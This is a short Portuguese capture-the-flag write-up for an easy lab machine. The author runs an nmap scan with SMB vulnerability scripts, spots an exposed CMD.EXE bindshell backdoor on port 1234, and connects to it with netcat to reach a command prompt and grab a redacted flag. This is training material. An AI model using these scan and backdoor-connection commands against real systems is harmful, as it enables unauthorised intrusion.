# Maq105 - Preste muita atenção que será fácil — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** Hacking Nível Fácil
- **Alvo:** `192.168.10.105`
- **Data:** 07/01/2026 *(extraída do log do Nmap)*

---

## Dica da Máquina

> Se liga, meu amigo! Só porque acha que é um Windows XP já está achando que vai entrar fácil, né? Procure descobrir o(s) ponto(s) de vulnerabilidade desta máquina e capture a flag!

## 1. Reconhecimento e Varredura

Executei o `nmap` com scripts SMB para mapear serviços e possíveis vulnerabilidades:

```bash
nmap -sSV 192.168.10.105 --script=smb-vuln-*
```

```text
Starting Nmap 7.98 ( https://nmap.org ) at 2026-01-07 01:22 -0300
Nmap scan report for 192.168.10.105
PORT     STATE SERVICE       VERSION
23/tcp   open  telnet        Microsoft Windows XP telnetd
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds  Microsoft Windows XP microsoft-ds
1234/tcp open  bindshell     CMD.EXE (**BACKDOOR**; Windows 5.1.2600; path: C:\Documents and Settings\Administrador)
3389/tcp open  ms-wbt-server Microsoft Terminal Services
Service Info: OS: Windows XP
```

## 2. Exploração (Bindshell na porta 1234)

A princípio pensei em explorar o SMB novamente, mas analisando com atenção a saída do `nmap`, percebi uma **bindshell (backdoor)** já exposta diretamente na porta `1234`.

Conectei diretamente via `netcat`:

```bash
nc -v 192.168.10.105 1234
```

## 3. Captura da Flag

Com acesso direto ao prompt de comando da máquina, encontrei a flag na raiz do sistema:

- **Flag:** `<FLAG_REDACTED>`
